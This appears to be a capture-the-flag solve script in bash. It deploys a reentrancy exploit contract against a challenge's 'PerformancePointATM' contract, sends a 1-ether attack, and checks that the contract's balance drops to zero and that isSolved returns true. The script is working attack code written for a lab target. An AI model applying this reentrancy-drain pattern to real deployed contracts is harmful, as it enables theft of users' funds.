#!/usr/bin/env bash
# PP Farming solve — deploy the reentrancy Exploit with a 1-ether deposit.
# Fill these from the launched instance (TCP launcher gives RPC + player PK + ATM addr):
#   RPC=...   PK=0x...   ATM=0x...   (PerformancePointATM address)
set -euo pipefail
: "${RPC:?set RPC}" "${PK:?set PK}" "${ATM:?set ATM}"
HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"

echo "[*] balance before:"; cast balance "$ATM" --rpc-url "$RPC"

# 1) Deploy Exploit(ATM)  — receive() must be live BEFORE the attack (not in ctor).
#    NOTE: --constructor-args must come LAST (forge 1.7.1 variadic clap swallows --json otherwise).
EXP=$(forge create --rpc-url "$RPC" --private-key "$PK" --broadcast --json \
  "$HERE/Exploit.sol:Exploit" \
  --constructor-args "$ATM" | sed -n 's/.*"deployedTo":"\([^"]*\)".*/\1/p')
echo "[*] Exploit deployed at: $EXP"

# 2) attack{value: 1 ether}() — deposits 1e then reentrant-drains to 0.
cast send "$EXP" "attack()" --value 1ether --rpc-url "$RPC" --private-key "$PK"

echo "[*] balance after:"; cast balance "$ATM" --rpc-url "$RPC"
echo "[*] isSolved:"; cast call "$ATM" "isSolved()(bool)" --rpc-url "$RPC"
